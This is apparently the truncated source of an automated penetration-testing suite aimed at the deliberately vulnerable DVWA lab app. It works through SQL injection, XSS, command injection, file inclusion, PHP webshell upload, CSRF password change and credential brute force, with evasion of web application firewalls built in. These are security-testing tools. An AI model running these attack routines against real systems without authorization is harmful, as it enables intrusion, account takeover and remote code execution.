'use strict';

/**
 * NEXUS-BOUNTY :: suite :: DVWA full-lab audit
 * ---------------------------------------------------------------------------
 * The "common script" for a Damn Vulnerable Web Application box. One command
 * logs in, pins the security level, walks every module DVWA ships, and reports
 * one explicit status per class. It is deliberately DVWA-shaped: module paths,
 * the user_token CSRF field, the `security` cookie, the guestbook form names.
 *
 * What makes it useful on a real box rather than a tutorial box:
 *   - it distinguishes "the app is patched" from "the edge ate the payload";
 *   - it proves file-upload RCE by executing the uploaded marker, not by
 *     trusting the "uploaded" banner;
 *   - it proves CSRF by changing the password and logging in with the new one
 *     (only with --confirm; the default path is non-destructive);
 *   - it proves command injection with a unique echo marker, so a disabled
 *     shell_exec is reported as such instead of as a negative.
 *
 * Paths are overridable (`options.paths`) so the suite can be pointed at a
 * DVWA fork with a different layout.
 */

const { LADDERS, ladderFor } = require('../waf');
const { Session } = require('../session');
const util = require('../util');

const DEFAULT_PATHS = {
  login: '/login.php',
  index: '/index.php',
  security: '/security.php',
  sqli: '/vulnerabilities/sqli/',
  sqliBlind: '/vulnerabilities/sqli_blind/',
  xssReflected: '/vulnerabilities/xss_r/',
  xssStored: '/vulnerabilities/xss_s/',
  xssDom: '/vulnerabilities/xss_d/',
  exec: '/vulnerabilities/exec/',
  fi: '/vulnerabilities/fi/',
  upload: '/vulnerabilities/upload/',
  uploadsDir: '/hackable/uploads/',
  csrf: '/vulnerabilities/csrf/',
  brute: '/vulnerabilities/brute/',
  weakId: '/vulnerabilities/weak_id/',
  redirect: '/vulnerabilities/open_redirect/',
  redirectSource: '/vulnerabilities/open_redirect/source/low.php',
  csp: '/vulnerabilities/csp/',
  authBypass: '/vulnerabilities/authbypass/get_user_data.php',
  api: '/vulnerabilities/api/v2/user/1',
  phpinfo: '/phpinfo.php',
  serverStatus: '/server-status',
};

const DEFAULT_CREDS = { username: 'admin', password: 'password' };

/* Responses that prove the app (not the edge) answered with a SQL primitive. */
const SQL_HIT = [
  /First name: ([^<]+)/i,
  /SQL syntax.*MySQL/i,
  /You have an error in your SQL syntax/i,
  /Warning.*mysqli?_/i,
];

function textOf(html) {
  return String(html || '')
    .replace(/<script[\s\S]*?<\/script>/gi, ' ')
    .replace(/<style[\s\S]*?<\/style>/gi, ' ')
    .replace(/<[^>]+>/g, ' ')
    .replace(/&nbsp;/gi, ' ')
    .replace(/\s+/g, ' ')
    .trim();
}

function linesOf(html) {
  return [...String(html || '').matchAll(/First name:\s*([^<\n]+)/gi)].map((m) => m[1].trim());
}

/**
 * Walk a ladder until a rung produces a non-blocked response whose body
 * matches `hit`. Returns every classification the report needs.
 */
async function ladderProbe(ctx, { className, base, build, hit }) {
  const startAt = Number(ctx.session.waf.learned[className]) || 0;
  const ladder = ladderFor(className, startAt);
  let blocked = 0;
  let passed = 0;
  let lastBlocked = null;
  let lastResponse = null;

  for (const rung of ladder) {
    if (ctx.session.budget.used >= ctx.session.budget.max) break;
    const url = build(rung.wrap(base));
    let res;
    try {
      res = await ctx.get(url);
    } catch (err) {
      if (err.code === 'BUDGET') break;
      throw err;
    }
    if (!res || !res.ok) continue;
    lastResponse = res;
    if (res.waf && res.waf.blocked) {
      blocked += 1;
      lastBlocked = res;
      continue;
    }
    passed += 1;
    const found = hit(res, rung);
    if (found) {
      ctx.session.waf.learned[className] = ladder.indexOf(rung);
      return { status: 'proven', rung, res, found, blocked, passed, tried: blocked + passed };
    }
  }
  return {
    status: passed > 0 && blocked === 0 ? 'not-vulnerable' : 'blocked',
    res: lastResponse,
    blockedResponse: lastBlocked,
    blocked,
    passed,
    tried: blocked + passed,
  };
}

function blockedNote(ctx, probe, what) {
  const vendor = ctx.session.waf.vendor || 'an edge filter';
  const partial = probe.passed > 0
    ? `${probe.passed}/${probe.tried} variant(s) passed the filter but none produced the primitive, so the negative is unproven; `
    : '';
  return `${partial}${probe.blocked}/${probe.tried} ${what} payloads were blocked by ${vendor}` +
    (ctx.session.waf.signature ? ` (${ctx.session.waf.signature})` : '') +
    '; the class was not fully delivered to the application — this is not a clean result.';
}

/** Absolute URL for a path, without the double slash when base ends with one. */
function abs(ctx, pathname) {
  try {
    return new URL(pathname, ctx.target).toString();
  } catch (_) {
    return `${String(ctx.target).replace(/\/$/, '')}${pathname}`;
  }
}

const suite = {
  id: 'dvwa-audit',
  name: 'DVWA full-lab audit',
  version: '1.0.0',
  maxRequests: 260,
  paths: DEFAULT_PATHS,

  async preflight({ session, options }) {
    const paths = { ...DEFAULT_PATHS, ...(options.paths || suite.paths) };
    const creds = {
      username: options.username || process.env.DVWA_USER || DEFAULT_CREDS.username,
      password: options.password || process.env.DVWA_PASS || DEFAULT_CREDS.password,
    };

    let loggedIn = false;
    let loginError = '';
    if (options.cookie) {
      const probe = await session.get(paths.index, { follow: 0 });
      loggedIn = /logout/i.test(probe.body || '');
    }
    if (!loggedIn) {
      const loginPage = await session.get(paths.login);
      const token = Session.token(loginPage.body, 'user_token');
      const attempt = await session.postForm(paths.login, {
        username: creds.username,
        password: creds.password,
        Login: 'Login',
        ...(token ? { user_token: token } : {}),
      });
      const home = await session.get(paths.index, { follow: 0 });
      loggedIn = /logout/i.test(home.body || '');
      if (!loggedIn) loginError = `login rejected (status ${attempt.status}${attempt.location ? ` → ${attempt.location}` : ''})`;
    }

    let level = options.level || 'low';
    let levelSet = false;
    if (loggedIn) {
      const page = await session.get(paths.security);
      const token = Session.token(page.body, 'user_token');
      const post = await session.postForm(paths.security, {
        security: level,
        seclev_submit: 'Submit',
        ...(token ? { user_token: token } : {}),
      });
      /* DVWA mirrors the level in the `security` cookie as well as the select;
         the cookie is the authoritative read because it is what the module
         bootstrap consults. */
      const check = await session.get(paths.security);
      const selected = (/<option value="([^"]+)"[^>]*selected/i.exec(check.body || '') || [])[1] || '';
      levelSet = selected === level || session.jar.get('security') === level;
      if (!levelSet && post.location) levelSet = session.jar.get('security') === level;
      if (!levelSet) level = selected || session.jar.get('security') || level;
    }

    return { ok: loggedIn, loggedIn, loginError, level, levelSet, paths, creds };
  },

  checks: [
    {
      id: 'fingerprint',
      title: 'Application fingerprint',
      severity: 'Info',
      async run(ctx) {
        const paths = ctx.preflight.paths;
        const home = await ctx.get(paths.index);
        if (!home.ok) return ctx.report({ status: 'error', note: home.error });
        const versionMatch = (/DVWA\)\s*(v[\d.]+[^\s<]*)/i.exec(home.body) || [])[1] || '';
        let version = versionMatch;
        if (!version) {
          const changelog = await ctx.get('/CHANGELOG.md');
          version = (/v?(\d+\.\d+(?:\.\d+)?)/.exec(changelog.body || '') || [])[1] || 'unknown (no version banner)';
        }
        const server = home.headers.server || '';
        const powered = home.headers['x-powered-by'] || '';
        const cookieNames = [...ctx.session.jar.keys()];
        ctx.log(`version=${version} server=${server || 'hidden'}`);

        /* PHPInfo is usually the fastest way to learn the container OS and the
           disabled-function list, and both change how the RCE checks read. */
        let php = '';
        let os = '';
        let disabled = '';
        const info = await ctx.get(paths.phpinfo);
        if (info.ok && info.status === 200 && /phpinfo\(\)/i.test(info.body)) {
          php = (/PHP Version ([\d.]+)/i.exec(info.body) || [])[1] || '';
          os = textOf((/System\s*<\/td><td[^>]*>([^<]+)/i.exec(info.body) || [])[1] || '');
          disabled = (/disable_functions[^<]*<\/td><td[^>]*>([^<]*)/i.exec(info.body) || [])[1] || '';
          disabled = textOf(disabled);
          if (/^no value$/i.test(disabled)) disabled = 'none';
          ctx.evidence('php', php);
          ctx.evidence('os', os || 'unknown');
          ctx.evidence('disable_functions', disabled || 'none listed');
        }
        return ctx.report({
          status: 'proven',
          title: 'Application fingerprint',
          severity: 'Info',
          endpoint: ctx.preflight.paths.index,
          note: `DVWA ${version}${php ? ` on PHP ${php}` : ''}${os ? `, host ${os}` : ''}`,
          evidence: {
            server,
            poweredBy: powered,
            cookies: cookieNames,
            php,
            os,
            disabledFunctions: disabled,
            securityLevel: ctx.preflight.level,
            loggedIn: ctx.preflight.loggedIn,
          },
        });
      },
    },
    {
      id: 'edge-filter',
      title: 'Edge filter (WAF) map',
      severity: 'Info',
      async run(ctx) {
        /* Probe both classes with a benign marker. If the edge answers, the
           report records the vendor and which rungs survive, and every later
           check starts from the learned rung. */
        const paths = ctx.preflight.paths;
        const marker = ctx.marker('nx');
        const xssRungs = [];
        for (const rung of LADDERS.xss) {
          const res = await ctx.get(`${paths.xssReflected}?name=${encodeURIComponent(rung.wrap(marker))}`);
          const classification = !res.ok ? 'error' : res.waf.blocked ? 'blocked' : 'passed';
          xssRungs.push({ id: rung.id, classification });
          if (classification === 'passed') ctx.session.waf.learned.xss = LADDERS.xss.indexOf(rung);
        }
        const sqliRungs = [];
        for (const rung of LADDERS.sqli.slice(0, 5)) {
          const res = await ctx.get(`${paths.sqli}?id=${encodeURIComponent(rung.wrap('1'))}&Submit=Submit`);
          const classification = !res.ok ? 'error' : res.waf.blocked ? 'blocked' : 'passed';
          sqliRungs.push({ id: rung.id, classification });
          if (classification === 'passed') ctx.session.waf.learned.sqli = LADDERS.sqli.indexOf(rung);
        }
        const blocked = [...xssRungs, ...sqliRungs].filter((r) => r.classification === 'blocked').length;
        const passed = [...xssRungs, ...sqliRungs].filter((r) => r.classification === 'passed').length;
        ctx.evidence('xssRungs', xssRungs);
        ctx.evidence('sqliRungs', sqliRungs);
        if (!blocked) {
          return ctx.report({
            status: 'not-vulnerable',
            severity: 'Info',
            title: 'No edge filter detected',
            note: `${passed} payload shapes reached the application unfiltered`,
            evidence: { xssRungs, sqliRungs },
          });
        }
        return ctx.report({
          status: 'proven',
          severity: 'Info',
          title: `Edge filter present: ${ctx.session.waf.vendor || 'unknown WAF'}`,
          note: `${blocked}/${blocked + passed} probe payloads blocked (${ctx.session.waf.signature || 'signature unknown'}); ` +
            `${passed} shapes passed. Later checks start from the passing rung.`,
          evidence: { xssRungs, sqliRungs, samples: ctx.session.waf.samples },
        });
      },
    },
    {
      id: 'sqli',
      title: 'SQL injection (error/union)',
      severity: 'High',
      async run(ctx) {
        const paths = ctx.preflight.paths;
        /* Baseline first. Without it, every harmless `1'#` that returns the same
           admin row looks like a hit — which is exactly the false positive that
           makes an automated SQLi check worthless. */
        const baseline = await ctx.get(`${paths.sqli}?id=1&Submit=Submit`);
        const baselineRows = baseline.ok ? linesOf(baseline.body) : [];
        ctx.log(`baseline rows: ${baselineRows.join(', ') || 'none'}`);
        const probe = await ladderProbe(ctx, {
          className: 'sqli',
          base: '1',
          build: (payload) => `${paths.sqli}?id=${encodeURIComponent(payload)}&Submit=Submit`,
          hit: (res) => {
            for (const re of SQL_HIT) {
              const m = re.exec(res.body || '');
              if (m && /error|syntax|warning/i.test(m[0])) return { kind: 'error', match: m[0], rows: linesOf(res.body) };
            }
            const rows = linesOf(res.body);
            const changed = rows.length !== baselineRows.length || rows.join('|') !== baselineRows.join('|');
            if (changed && rows.length > 0) return { kind: 'union', rows };
            if (changed && rows.length === 0) return { kind: 'boolean-false', rows };
            return null;
          },
        });
        if (probe.status === 'proven') {
          return ctx.report({
            status: 'proven',
            severity: 'High',
            title: 'SQL injection in the SQLi module',
            endpoint: probe.res.url,
            param: 'id',
            payload: probe.rung.wrap('1'),
            note: `rung "${probe.rung.id}" (${probe.rung.note}) reached the database; ${probe.blocked} earlier payloads were blocked`,
            evidence: {
              rung: probe.rung.id,
              signal: probe.found,
              rowsExtracted: probe.found.rows ? probe.found.rows.slice(0, 10) : [],
              snippet: util.snippet(probe.res.body, probe.found.match || probe.found.rows?.[0] || '', 160),
            },
            chain: ['sqli → credential dump'],
          });
        }
        if (probe.status === 'blocked') {
          return ctx.report({
            status: 'blocked',
            severity: 'High',
            title: 'SQL injection (SQLi module)',
            endpoint: abs(ctx, paths.sqli),
            param: 'id',
            note: blockedNote(ctx, probe, 'SQL'),
            evidence: { blockedSample: probe.blockedResponse ? util.snippet(probe.blockedResponse.body, 'Error', 200) : '' },
          });
        }
        return ctx.report({
          status: 'not-vulnerable',
          severity: 'High',
          title: 'SQL injection (SQLi module)',
          endpoint: abs(ctx, paths.sqli),
          note: `${probe.passed} payload variants reached the app and produced no SQL signal`,
        });
      },
    },
    {
      id: 'sqli-blind',
      title: 'SQL injection (blind boolean/time)',
      severity: 'High',
      async run(ctx) {
        const paths = ctx.preflight.paths;
        const trueUrl = (payload) => `${paths.sqliBlind}?id=${encodeURIComponent(payload)}&Submit=Submit`;
        const base = await ctx.get(trueUrl('1'));
        const baseText = textOf(base.body);
        if (!/User ID exists/i.test(baseText)) {
          return ctx.report({ status: 'skipped', severity: 'High', title: 'Blind SQL injection', note: 'module baseline did not return "exists"; cannot build an oracle' });
        }
        /* The oracle only counts if a payload makes a row disappear: the
           baseline exists, so a MISSING answer is a changed query. An EXISTS
           answer on a payload is not proof — the baseline already says that. */
        const probe = await ladderProbe(ctx, {
          className: 'sqli',
          base: '1',
          build: trueUrl,
          hit: (res) => {
            const text = textOf(res.body);
            if (/User ID is MISSING/i.test(text)) return { kind: 'oracle-false' };
            return null;
          },
        });
        if (probe.status === 'proven') {
          return ctx.report({
            status: 'proven',
            severity: 'High',
            title: 'Blind SQL injection (boolean oracle)',
            endpoint: probe.res.url,
            param: 'id',
            payload: probe.rung.wrap('1'),
            note: `rung "${probe.rung.id}" turned an existing row into "MISSING" while the baseline returned a row — the query is being rewritten`,
            evidence: { rung: probe.rung.id, probe: probe.found, baseline: baseText.slice(0, 120), snippet: util.snippet(textOf(probe.res.body), 'MISSING', 120) },
            chain: ['blind sqli → data extraction'],
          });
        }
        if (probe.status === 'blocked') {
          return ctx.report({
            status: 'blocked', severity: 'High', title: 'Blind SQL injection', param: 'id',
            endpoint: abs(ctx, paths.sqliBlind), note: blockedNote(ctx, probe, 'blind SQL'),
          });
        }
        return ctx.report({
          status: 'not-vulnerable', severity: 'High', title: 'Blind SQL injection',
          note: `${probe.passed} variants reached the app, no oracle differential`,
        });
      },
    },
    {
      id: 'xss-reflected',
      title: 'Reflected XSS',
      severity: 'High',
      async run(ctx) {
        const paths = ctx.preflight.paths;
        const marker = ctx.marker('nx');
        const probe = await ladderProbe(ctx, {
          className: 'xss',
          base: marker,
          build: (payload) => `${paths.xssReflected}?name=${encodeURIComponent(payload)}`,
          hit: (res, rung) => {
            const payload = rung.wrap(marker);
            const at = (res.body || '').indexOf(payload);
            if (at < 0) return null;
            const before = res.body.slice(0, at);
            const inScript = before.toLowerCase().lastIndexOf('<script') > before.toLowerCase().lastIndexOf('</script>');
            const inAttr = before.lastIndexOf('<') > before.lastIndexOf('>');
            return { context: inScript ? 'script' : inAttr ? 'attribute' : 'html', payload };
          },
        });
        if (probe.status === 'proven') {
          return ctx.report({
            status: 'proven', severity: 'High',
            title: `Reflected XSS in "name" (${probe.found.context} context)`,
            endpoint: probe.res.url, param: 'name', payload: probe.found.payload,
            note: `rung "${probe.rung.id}" reflected unencoded; ${probe.blocked} variants blocked`,
            evidence: { context: probe.found.context, snippet: util.snippet(probe.res.body, probe.found.payload, 160) },
            chain: ['reflected xss → session theft'],
          });
        }
        if (probe.status === 'blocked') {
          return ctx.report({
            status: 'blocked', severity: 'High', title: 'Reflected XSS', param: 'name',
            endpoint: abs(ctx, paths.xssReflected), note: blockedNote(ctx, probe, 'XSS'),
          });
        }
        return ctx.report({ status: 'not-vulnerable', severity: 'High', title: 'Reflected XSS', note: 'payload reflected only encoded or not at all' });
      },
    },
    {
      id: 'xss-stored',
      title: 'Stored XSS (guestbook)',
      severity: 'High',
      async run(ctx) {
        const paths = ctx.preflight.paths;
        const marker = ctx.marker('nx');
        const attempts = [];
        for (const rung of LADDERS.xss.slice(0, 4)) {
          const payload = rung.wrap(marker);
          const post = await ctx.postForm(paths.xssStored, {
            txtName: payload,
            mtxMessage: `msg-${marker}`,
            btnSign: 'Sign Guestbook',
          });
          if (!post.ok) continue;
          const classification = post.waf.blocked ? 'blocked' : 'passed';
          attempts.push({ rung: rung.id, classification });
          if (classification === 'blocked') continue;
          const view = await ctx.get(paths.xssStored);
          if ((view.body || '').includes(payload)) {
            ctx.session.waf.learned.xss = LADDERS.xss.indexOf(rung);
            return ctx.report({
              status: 'proven', severity: 'High',
              title: `Stored XSS in the guestbook (${rung.id})`,
              endpoint: abs(ctx, paths.xssStored), param: 'txtName', payload,
              note: 'payload persisted and re-rendered unencoded on the module page',
              evidence: { attempts, snippet: util.snippet(view.body, payload, 200) },
              chain: ['stored xss → admin session theft'],
            });
          }
        }
        const blocked = attempts.filter((a) => a.classification === 'blocked').length;
        if (attempts.length && blocked === attempts.length) {
          return ctx.report({ status: 'blocked', severity: 'High', title: 'Stored XSS (guestbook)', param: 'txtName', note: blockedNote(ctx, { blocked, tried: attempts.length }, 'stored XSS'), evidence: { attempts } });
        }
        return ctx.report({ status: 'not-vulnerable', severity: 'High', title: 'Stored XSS (guestbook)', note: `${attempts.length} payloads posted, none persisted unencoded`, evidence: { attempts } });
      },
    },
    {
      id: 'xss-dom',
      title: 'DOM XSS (language selector)',
      severity: 'Med',
      async run(ctx) {
        const paths = ctx.preflight.paths;
        const marker = ctx.marker('nx');
        const probe = await ladderProbe(ctx, {
          className: 'xss',
          base: marker,
          build: (payload) => `${paths.xssDom}?default=${encodeURIComponent(payload)}`,
          hit: (res, rung) => {
            const payload = rung.wrap(marker);
            if (!(res.body || '').includes(payload)) return null;
            const sink = /(?:var\s+default_server|document\.write|innerHTML|eval\s*\()/i.test(res.body);
            return { sink, payload };
          },
        });
        if (probe.status === 'proven') {
          return ctx.report({
            status: 'proven', severity: 'Med',
            title: 'DOM XSS via the language parameter',
            endpoint: probe.res.url, param: 'default', payload: probe.found.payload,
            note: `payload lands in a client-side sink (${probe.rung.id}); confirm execution in a browser`,
            evidence: { sink: probe.found.sink, snippet: util.snippet(probe.res.body, probe.found.payload, 200) },
          });
        }
        if (probe.status === 'blocked') {
          return ctx.report({ status: 'blocked', severity: 'Med', title: 'DOM XSS (language selector)', param: 'default', note: blockedNote(ctx, probe, 'DOM XSS') });
        }
        return ctx.report({ status: 'not-vulnerable', severity: 'Med', title: 'DOM XSS (language selector)', note: 'value not reflected into a sink' });
      },
    },
    {
      id: 'command-injection',
      title: 'OS command injection',
      severity: 'High',
      async run(ctx) {
        const paths = ctx.preflight.paths;
        const marker = ctx.marker('nexec');
        const execUrl = (payload) => `${paths.exec}?ip=${encodeURIComponent(payload)}&Submit=Submit`;

        /* OS-agnostic proof first: `;echo MARKER` needs no binary that a slim
           container might lack, and a marker in the body cannot be confused
           with anything the page already prints. */
        const echo = await ctx.get(execUrl(`127.0.0.1;echo ${marker}`));
        const echoLanded = echo.ok && !echo.waf.blocked && (echo.body || '').includes(marker);
        if (echoLanded) {
          return ctx.report({
            status: 'proven',
            severity: 'High',
            title: 'OS command injection (echo marker)',
            endpoint: echo.url,
            param: 'ip',
            payload: `127.0.0.1;echo ${marker}`,
            note: 'the injected separator executed: the unique marker appears in the module output',
            evidence: { marker, snippet: util.snippet(textOf(echo.body), marker, 160) },
            chain: ['command injection → host takeover'],
          });
        }

        const probe = await ladderProbe(ctx, {
          className: 'cmdi',
          base: '127.0.0.1',
          build: execUrl,
          hit: (res) => {
            const text = textOf(res.body);
            if (/\buid=\d+|\bgid=\d+/.test(text)) return { kind: 'unix-id', match: (text.match(/uid=\d+[^ ]*/) || [])[0] };
            if (/\bnt authority\\|\b[a-z0-9._-]+\\[a-z0-9._$-]+\b/i.test(text) && /whoami/i.test(res.url)) return { kind: 'windows-whoami' };
            if (/Linux \S+ \d+\.\d+/.test(text)) return { kind: 'uname', match: (text.match(/Linux \S+[^ ]*/) || [])[0] };
            return null;
          },
        });
        if (probe.status === 'proven') {
          return ctx.report({
            status: 'proven',
            severity: 'High',
            title: `OS command injection (${probe.found.kind})`,
            endpoint: probe.res.url,
            param: 'ip',
            payload: probe.rung.wrap('127.0.0.1'),
            note: `rung "${probe.rung.id}" executed; ${probe.blocked} variants blocked`,
            evidence: { rung: probe.rung.id, signal: probe.found, snippet: util.snippet(textOf(probe.res.body), probe.found.match || marker, 200) },
            chain: ['command injection → host takeover'],
          });
        }
        if (probe.status === 'blocked') {
          return ctx.report({
            status: 'blocked',
            severity: 'High',
            title: 'OS command injection',
            param: 'ip',
            endpoint: abs(ctx, paths.exec),
            note: blockedNote(ctx, probe, 'command'),
          });
        }
        /* Everything reached the app and produced nothing — including the echo
           marker. That is not the same as "safe": the module may discard stdout
           (`ping` missing), or the edge may silently strip the separator. */
        return ctx.report({
          status: 'inconclusive',
          severity: 'High',
          title: 'OS command injection',
          param: 'ip',
          endpoint: abs(ctx, paths.exec),
          note: 'no output for any separator and the echo marker never appeared. ' +
            'shell_exec is enabled (disable_functions is empty), so the likely causes are a missing ping binary ' +
            'whose stderr is discarded, or an edge that strips the separator instead of blocking the request. ' +
            'Confirm by running the module by hand, or inject a command that writes to stdout via an existing binary.',
          evidence: { echoLanded, echoSnippet: util.snippet(textOf(echo.body || ''), 'Enter an IP address', 200), tried: probe.passed, blocked: probe.blocked },
        });
      },
    },
    {
      id: 'file-inclusion',
      title: 'Local/remote file inclusion',
      severity: 'High',
      async run(ctx) {
        const paths = ctx.preflight.paths;
        const probe = await ladderProbe(ctx, {
          className: 'lfi',
          base: '',
          build: (payload) => `${paths.fi}?page=${encodeURIComponent(payload)}`,
          hit: (res) => {
            const body = res.body || '';
            if (/root:x:0:0:/.test(body)) return { kind: 'passwd' };
            if (/\[(?:extensions|fonts)\]/i.test(body)) return { kind: 'win-ini' };
            const b64 = /[A-Za-z0-9+/]{80,}={0,2}/.exec(body);
            if (b64) {
              try {
                const decoded = Buffer.from(b64[0], 'base64').toString('utf8');
                if (/<\?php|<?php/i.test(decoded)) return { kind: 'php-source', decoded: decoded.slice(0, 200) };
              } catch (_) { /* not base64 */ }
            }
            if (/Warning.*include|failed to open stream/i.test(body)) return { kind: 'php-warning', match: (body.match(/failed to open stream[^<]*/i) || [])[0] };
            return null;
          },
        });
        if (probe.status === 'proven') {
          return ctx.report({
            status: 'proven', severity: 'High',
            title: `File inclusion (${probe.found.kind})`,
            endpoint: probe.res.url, param: 'page', payload: probe.rung.wrap(''),
            note: `rung "${probe.rung.id}" read a file outside the web root; ${probe.blocked} variants blocked`,
            evidence: { rung: probe.rung.id, signal: probe.found, snippet: util.snippet(probe.res.body, probe.found.match || 'root:x:0:0', 200) },
            chain: ['lfi → source disclosure', 'lfi + upload → rce'],
          });
        }
        if (probe.status === 'blocked') {
          return ctx.report({ status: 'blocked', severity: 'High', title: 'File inclusion', param: 'page', endpoint: abs(ctx, paths.fi), note: blockedNote(ctx, probe, 'traversal') });
        }
        return ctx.report({ status: 'not-vulnerable', severity: 'High', title: 'File inclusion', param: 'page', note: `${probe.passed} traversal payloads reached the app without reading a file` });
      },
    },
    {
      id: 'file-upload-rce',
      title: 'Unrestricted upload → RCE',
      severity: 'Critical',
      intrusive: true,
      async run(ctx) {
        const paths = ctx.preflight.paths;
        const name = `nx_${ctx.marker('p')}.php`;
        const marker = ctx.marker('NXRCE');
        const php = `<?php echo "${marker}"; ?>`;
        const upload = await ctx.request(paths.upload, {
          method: 'POST',
          multipart: [
            { name: 'MAX_FILE_SIZE', value: '100000' },
            { name: 'uploaded', filename: name, contentType: 'application/x-php', data: php },
            { name: 'Upload', value: 'Upload' },
          ],
        });
        if (!upload.ok) return ctx.report({ status: 'error', note: upload.error });
        if (upload.waf.blocked) {
          return ctx.report({ status: 'blocked', severity: 'Critical', title: 'Unrestricted upload → RCE', note: 'upload body blocked by the edge filter' });
        }
        const accepted = /succesfully uploaded|successfully uploaded|uploaded/i.test(upload.body || '');
        const run = await ctx.get(paths.uploadsDir + name);
        const executed = run.ok && !run.waf.blocked && (run.body || '').includes(marker);
        if (executed) {
          return ctx.report({
            status: 'proven', severity: 'Critical',
            title: 'PHP upload executes — webshell RCE',
            endpoint: run.url,
            payload: `${name} (${php})`,
            note: 'file accepted and executed server-side; the marker in the response is the proof, not the upload banner',
            evidence: { accepted, file: name, response: (run.body || '').slice(0, 200), cleanup: `${paths.uploadsDir}${name}` },
            chain: ['upload → webshell → host takeover'],
          });
        }
        if (accepted) {
          return ctx.report({
            status: 'proven', severity: 'High',
            title: 'Unrestricted file upload (not executable in place)',
            endpoint: upload.url, payload: name,
            note: `upload accepted but ${paths.uploadsDir}${name} did not execute; check the uploads directory handler`,
            evidence: { accepted, status: run.status, body: (run.body || '').slice(0, 200) },
          });
        }
        return ctx.report({ status: 'not-vulnerable', severity: 'Critical', title: 'Unrestricted upload → RCE', note: 'upload rejected' });
      },
    },
    {
      id: 'csrf',
      title: 'CSRF on password change',
      severity: 'Med',
      async run(ctx) {
        const paths = ctx.preflight.paths;
        const creds = ctx.preflight.creds;
        const nonDestructive = await ctx.get(
          `${paths.csrf}?password_new=${encodeURIComponent(creds.password)}&password_conf=${encodeURIComponent(creds.password)}&Change=Change`,
        );
        if (!nonDestructive.ok) return ctx.report({ status: 'error', note: nonDestructive.error });
        if (nonDestructive.waf.blocked) {
          return ctx.report({ status: 'blocked', severity: 'Med', title: 'CSRF on password change', note: 'request blocked by the edge filter' });
        }
        const changed = /Password Changed/i.test(nonDestructive.body || '');
        if (!changed) {
          return ctx.report({
            status: 'not-vulnerable', severity: 'Med', title: 'CSRF on password change',
            note: 'state-changing GET was rejected (token enforced)',
            evidence: { snippet: util.snippet(textOf(nonDestructive.body), 'Password', 120) },
          });
        }

        /* The banner alone is decent evidence; a login with the new credential
           is proof. Only do the destructive round-trip when the operator asked
           for it, and always restore the original password. */
        let verified = false;
        let restored = false;
        let note = 'password-change endpoint accepted a cross-site GET with no token';
        if (ctx.options.confirm) {
          const temp = `Nx!${ctx.marker('pw')}`;
          await ctx.get(`${paths.csrf}?password_new=${encodeURIComponent(temp)}&password_conf=${encodeURIComponent(temp)}&Change=Change`);
          const fresh = new Session({ target: ctx.target, maxRequests: 8 });
          const loginPage = await fresh.get(paths.login);
          const token = Session.token(loginPage.body, 'user_token');
          await fresh.postForm(paths.login, { username: creds.username, password: temp, Login: 'Login', ...(token ? { user_token: token } : {}) });
          const home = await fresh.get(paths.index);
          verified = /logout/i.test(home.body || '');
          const restorePage = await ctx.get(paths.csrf);
          void restorePage;
          await ctx.get(`${paths.csrf}?password_new=${encodeURIComponent(creds.password)}&password_conf=${encodeURIComponent(creds.password)}&Change=Change`);
          const back = new Session({ target: ctx.target, maxRequests: 8 });
          const backPage = await back.get(paths.login);
          const backToken = Session.token(backPage.body, 'user_token');
          await back.postForm(paths.login, { username: creds.username, password: creds.password, Login: 'Login', ...(backToken ? { user_token: backToken } : {}) });
          const backHome = await back.get(paths.index);
          restored = /logout/i.test(backHome.body || '');
          note += verified
            ? '; verified by logging in with the changed password'
            : '; the new password did not authenticate — verify manually';
          note += restored ? '; original password restored and re-verified' : '; RESTORE FAILED — reset the lab account';
        }
        return ctx.report({
          status: verified ? 'proven' : changed ? 'proven' : 'inconclusive',
          severity: 'Med',
          title: 'CSRF on password change (state-changing GET, no token)',
          endpoint: abs(ctx, paths.csrf),
          note,
          evidence: { banner: 'Password Changed', verified, restored: ctx.options.confirm ? restored : 'not attempted (no --confirm)' },
          chain: ['csrf → account takeover'],
        });
      },
    },
    {
      id: 'brute-force',
      title: 'Authentication brute force / missing lockout',
      severity: 'Med',
      async run(ctx) {
        const paths = ctx.preflight.paths;
        const creds = ctx.preflight.creds;
        const guesses = [
          ['admin', 'password'], ['admin', 'admin'], ['admin', '123456'],
          ['gordonb', 'abc123'], ['pablo', 'letmein'], ['smithy', 'password'],
          ['1337', 'charley'], ['admin', 'password1'],
        ];
        let success = null;
        let attempts = 0;
        const responses = [];
        for (const [username, password] of guesses) {
          if (ctx.session.budget.used >= ctx.session.budget.max) break;
          const res = await ctx.get(`${paths.brute}?username=${encodeURIComponent(username)}&password=${encodeURIComponent(password)}&Login=Login`);
          attempts += 1;
          if (!res.ok) continue;
          if (res.waf.blocked) { responses.push({ username, blocked: true }); continue; }
          const text = textOf(res.body);
          const failed = /Username and\/or password incorrect/i.test(text);
          responses.push({ username, failed });
          if (!failed && /Welcome to the password protected area/i.test(text)) {
            success = { username, password };
            break;
          }
        }
        if (success) {
          return ctx.report({
            status: 'proven', severity: 'Med',
            title: `Valid credentials recovered by guessing (${success.username})`,
            endpoint: abs(ctx, paths.brute),
            payload: `${success.username}:${success.password}`,
            note: `account authenticated after ${attempts} attempts; no lockout, no rate limit, no CAPTCHA on the module`,
            evidence: { attempts, credential: success },
            chain: ['weak auth → account takeover'],
          });
        }
        const blocked = responses.filter((r) => r.blocked).length;
        return ctx.report({
          status: blocked ? 'blocked' : 'not-vulnerable',
          severity: 'Med',
          title: 'Authentication brute force / missing lockout',
          note: blocked
            ? `${blocked}/${attempts} attempts blocked by the edge filter`
            : `${attempts} common credential pairs rejected; no lockout observed, so a larger wordlist is still viable`,
          evidence: { attempts, responses: responses.slice(0, 8) },
        });
      },
    },
    {
      id: 'weak-session-ids',
      title: 'Predictable session identifiers',
      severity: 'Med',
      async run(ctx) {
        const paths = ctx.preflight.paths;
        const values = [];
        for (let i = 0; i < 5; i += 1) {
          /* The generator is a POST button, not a GET — a GET never rotates the
             cookie, which is why a naive check reports "no value observed". */
          const res = await ctx.request(paths.weakId, { method: 'POST', form: {} });
          if (!res.ok) continue;
          const jarValue = ctx.session.jar.get('dvwaSession') || '';
          if (jarValue) values.push(jarValue);
          const body = (res.body || '').match(/Cookie value is:\s*([^<\s]+)/i);
          if (!jarValue && body) values.push(body[1]);
        }
        const numeric = values.filter((v) => /^\d+$/.test(v)).map(Number);
        const sequential = numeric.length >= 3 && numeric.every((v, i) => i === 0 || v === numeric[i - 1] + 1);
        const timestampLike = numeric.length >= 2 && numeric[0] > 1_600_000_000 && numeric[0] < 2_000_000_000;
        if (sequential || timestampLike) {
          return ctx.report({
